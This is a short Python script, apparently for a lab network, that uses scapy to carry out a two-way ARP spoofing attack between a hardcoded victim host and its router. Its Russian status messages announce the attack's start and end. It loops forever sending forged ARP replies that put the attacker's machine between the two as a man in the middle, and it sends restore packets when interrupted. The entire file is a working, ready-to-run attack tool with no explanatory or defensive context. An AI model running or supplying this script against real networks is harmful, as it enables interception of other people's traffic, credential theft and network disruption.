from scapy.all import *
import time

victim_ip = '192.168.1.101'
victim_mac = '08:00:27:6c:54:88'
router_ip = '192.168.1.1'
router_mac = '08:00:27:29:40:ba'

def arp_spoof(dest_ip, dest_mac, source_ip):
    arp_packet = ARP(op="is-at", psrc=source_ip, pdst=dest_ip, hwdst=dest_mac)
    arp_head = Ether(dst=dest_mac)
    full_arp = arp_head / arp_packet
    sendp(full_arp, verbose=False)

def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
    arp_packet = ARP(op='is-at',psrc=source_ip, hwsrc=source_mac, pdst=dest_ip, hwdst=dest_mac)
    arp_head = Ether(src=source_mac, dst=dest_mac)
    full_arp = arp_head / arp_packet
    sendp(full_arp, verbose=False)

try:
    print("Начала ARP-спуф атаки, начинается отправка пакетов...")
    while True:
        arp_spoof(victim_ip, victim_mac, router_ip)
        arp_spoof(router_ip, router_mac, victim_ip)
        time.sleep(2)
except KeyboardInterrupt:
    print("Конец атаки, отправляем восстановительные пакеты")
    arp_restore(victim_ip, victim_mac, router_ip, router_mac)
    arp_restore(router_ip, router_mac, victim_ip, victim_mac)
    quit()
